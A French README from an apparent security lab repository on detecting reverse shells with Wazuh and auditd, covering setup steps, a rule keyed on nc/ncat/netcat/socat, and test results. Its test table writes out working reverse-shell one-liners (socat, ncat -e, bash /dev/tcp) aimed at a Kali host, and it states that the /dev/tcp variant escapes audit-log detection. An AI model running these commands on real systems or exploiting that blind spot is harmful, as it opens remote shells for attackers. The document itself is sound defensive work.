# Détection des reverse shells (Wazuh + auditd)

Ce document décrit comment on détecte l'exécution d'un reverse shell sur les VM victimes, et ce qu'on a mis en place pour y arriver.

## Le problème

Un reverse shell ne laisse pas de signature unique dans un fichier de log, contrairement à une injection SQL (`UNION SELECT`) ou à Log4Shell (`${jndi:}`). C'est juste un processus qui ouvre une connexion sortante. De plus, par défaut, Wazuh ne journalise **aucune** commande exécutée sur une machine : il n'y a donc rien à détecter tant qu'on n'a pas activé l'audit des commandes.

Pour voir les commandes, on utilise **auditd** (le système d'audit du noyau Linux), que Wazuh sait lire.

## Ce qu'on a fait, étape par étape

### 1. Installer et configurer auditd (sur la victime)

```bash
sudo apt install -y auditd
```

On ajoute la règle d'audit (fichier `infra/wazuh/auditd/audit-wazuh.rules` de ce dépôt) dans `/etc/audit/rules.d/`, puis on recharge :

```bash
sudo cp audit-wazuh.rules /etc/audit/rules.d/
sudo augenrules --load
sudo auditctl -l      # doit afficher les règles se terminant par -k audit-wazuh-c
```

Le nom de clé **`audit-wazuh-c`** est important : c'est celui que la règle Wazuh 80792 reconnaît. Avec un autre nom (on avait essayé `exec_cmd` au début), aucune alerte n'apparaît.

### 2. Faire lire les logs d'audit par l'agent (sur la victime)

Dans `/var/ossec/etc/ossec.conf`, avant `</ossec_config>` :

```xml
<localfile>
  <log_format>audit</log_format>
  <location>/var/log/audit/audit.log</location>
</localfile>
```

Puis on vérifie la config et on redémarre l'agent :

```bash
sudo /var/ossec/bin/wazuh-logcollector -t
sudo systemctl restart wazuh-agent
```

### 3. Vérifier que les commandes remontent

On lance une commande banale sur la victime (`whoami`, `id`), et dans le dashboard (Threat Hunting, filtre `rule.groups:audit_command`), elle apparaît avec la règle **80792** (« Audit: Command », niveau 3). Le décodage fonctionne. Les champs utiles sont `data.audit.command`, `data.audit.exe`, `data.audit.execve.a0/a1/...`, `data.audit.auid`.

### 4. Écrire la règle de détection (sur le manager)

La règle **100206** (fichier `infra/wazuh/local_rules.xml`) se déclenche quand un outil de reverse shell est exécuté (`nc`, `ncat`, `netcat`, `socat`). On détecte le **nom de l'outil** plutôt qu'un argument précis, car la position des arguments (`-e`, `/bin/bash`...) change d'un outil à l'autre. Niveau 10.

### 5. Réduire le bruit

Journaliser toutes les commandes génère des milliers d'événements (surtout pendant les `apt install`). On surcharge donc la règle **80792 en niveau 0** : les commandes ordinaires ne sont plus ni alertées ni indexées, mais auditd continue d'enregistrer en local et la règle 100206 se déclenche toujours (une règle enfant se déclenche même si sa parente est en niveau 0).

## Installation sur le manager

```bash
sudo cp local_rules_reverse_shell.xml /var/ossec/etc/rules/
sudo /var/ossec/bin/wazuh-analysisd -t      # aucune ligne ERROR attendue
sudo systemctl restart wazuh-manager
```

## Tests réalisés (19/11/2026, Wazuh 4.14.10)

| Test | Commande (sur la victime) | Résultat attendu | Obtenu |
|---|---|---|---|
| Commande banale | `ls`, `pwd` | aucune alerte (niveau 0) | OK |
| Reverse shell par outil | `socat TCP:<kali>:4444 EXEC:/bin/bash` | alerte outil de reverse shell | OK |
| Reverse shell par outil | `ncat -e /bin/bash <kali> 4444` | alerte outil de reverse shell | OK |
| Reverse shell bash/dev/tcp | `bash -i >& /dev/tcp/<kali>/4444 0>&1` | **non détecté** par Wazuh | OK (confirme la limite) |

Côté Kali, on écoute avec `nc -lvnp 4444` avant chaque test.

## Limite importante

Le reverse shell `bash -i >& /dev/tcp/IP/PORT` n'est **pas détectable** par Wazuh : la redirection `/dev/tcp` est gérée en interne par bash, ce n'est pas une commande exécutée, donc elle n'apparaît dans aucun log d'audit (seul `bash -i` est journalisé, et c'est aussi ce que fait une session normale). Ce cas relève de **Security Onion**, qui voit la connexion réseau sortante vers l'attaquant. C'est la justification d'avoir les deux outils : chacun couvre l'angle mort de l'autre.

## À faire

- Installer auditd et la config agent sur la victime Windows (via Sysmon, autre mécanisme).
- Ajouter un scénario Security Onion pour prouver la détection du `bash /dev/tcp` côté réseau.
- Éventuellement une règle pour les reverse shells en Python/Perl (code socket dans les arguments).
